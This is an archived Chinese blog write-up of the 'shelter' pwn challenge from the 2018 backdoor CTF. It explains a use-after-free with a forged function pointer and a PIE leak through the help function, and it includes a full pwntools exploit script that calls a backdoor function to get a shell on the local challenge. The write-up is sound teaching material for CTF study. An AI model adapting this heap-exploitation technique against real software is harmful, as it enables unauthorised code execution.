---
title: 2018 backdoor CTF // Swings' Blog 浮生若梦
author: Swing
blog_name: Swings' Blog 浮生若梦
blog_url: https://bestwing.me/
source_url: https://bestwing.me/2018-backdoor-CTF-Pwn.html
published_at: '2018-03-18'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: Know it then hack it!
license: 版权归原作者所有
content_hash: sha256:38c8d37f48911a9ae3aa97179ae0451a648fed1027a7c3af7026c3cd44bec779
---

> **原文标题**：2018 backdoor CTF // Swings' Blog 浮生若梦
> **作者 / 博客**：Swing（[Swings' Blog 浮生若梦](https://bestwing.me/)）
> **原文链接**：<https://bestwing.me/2018-backdoor-CTF-Pwn.html>
> **发布日期**：2018-03-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

BEGIN_PAYLOAD20180319

shelter

简单分析下逻辑和思路，程序

```bash
pwndbg> checksec
[*] '/media/psf/Home/MyCTF/backdoor-ctf/pwn/challenge'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

基本保护全开。程序主要有三个功能，一个 `now note`，新建chunk

其逻辑如下
[![](https://bestwing.me/images/2018-backdoor-CTF/2018-03-19-19-12-18.jpg)](/images/2018-backdoor-CTF/2018-03-19-19-12-18.jpg)
`delete`，删除chunk 逻辑如下

[![](https://bestwing.me/images/2018-backdoor-CTF/2018-03-19-19-13-01.jpg)](/images/2018-backdoor-CTF/2018-03-19-19-13-01.jpg)
会发现，对函数指针`elems`进行`free`后并没有进一步去设置为空。
[![](https://bestwing.me/images/2018-backdoor-CTF/2018-03-19-19-17-10.jpg)](/images/2018-backdoor-CTF/2018-03-19-19-17-10.jpg)
在delete的过程中，我们发现程序有一条指令为`call rdx`，进一步调试的过程中我们发现`rdx`的值为`elems`有关，所以如果我们可以控制或者伪造一个函数指针，然后去call，就控制了程序的流程
`help`，打印help函数的地址，由此我们可以泄漏程序地址

[![](https://bestwing.me/images/2018-backdoor-CTF/2018-03-19-19-14-34.jpg)](/images/2018-backdoor-CTF/2018-03-19-19-14-34.jpg)
在程序中，我们还发现了后门函数

[![](https://bestwing.me/images/2018-backdoor-CTF/2018-03-19-19-15-23.jpg)](/images/2018-backdoor-CTF/2018-03-19-19-15-23.jpg)，所以总体思路就是泄漏PIE，伪造指针控制程序流程。

```python
#!/usr/bin/env python
# coding=utf-8
from pwn import *

context.log_level = 'debug'
context.terminal =['tmux','splitw','-h']

elf = ELF("challenge")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")

r = process("challenge")

def new_note(content):
    r.readuntil("choice >")
    r.writeline("1")
    r.readuntil("Enter content >")
    r.writeline(str(content))
    addr= r.readline()
    addr = addr[11:-2]
    return int(addr,16)

def delete_note(index):
    r.readuntil("choice >")
    r.writeline("2")
    r.readuntil("Enter index to delete note >")
    r.writeline(str(index))

def help():
    r.readuntil("choice >")
    r.writeline("3")
    local_addr = r.readline()
    local_addr = local_addr[17:-2]
    return int(local_addr,16)
    printa(local_addr)

# leak pie
pie_addr = int(help())
log.info("pie_addr: {}".format(pie_addr))

getshell_addf = pie_addr - 0xC1A+0xA30
log.info("getshell_addf:{}".format(hex(getshell_addf)))
# gdb.attach(r)
pause()

chunk_addr = new_note("A"*8)
log.info("chunk addr: {}".format(hex(chunk_addr)))
next_chunk_addr = chunk_addr + 0x100
log.info("next chunk addr: {}".format(hex(next_chunk_addr)))

# fake function pointer --- getshell
pause()
evil_chunk_addr = new_note(p64(next_chunk_addr+0x10)+p64(getshell_addf))

elems_addr = getshell_addf + (0x202040-0xa30)
evil_index = ((evil_chunk_addr+0x8)-elems_addr) /8
print(evil_index)
pause()
delete_note(evil_index)
pause()
r.interactive()
```

EOFCHECKSUM_OK
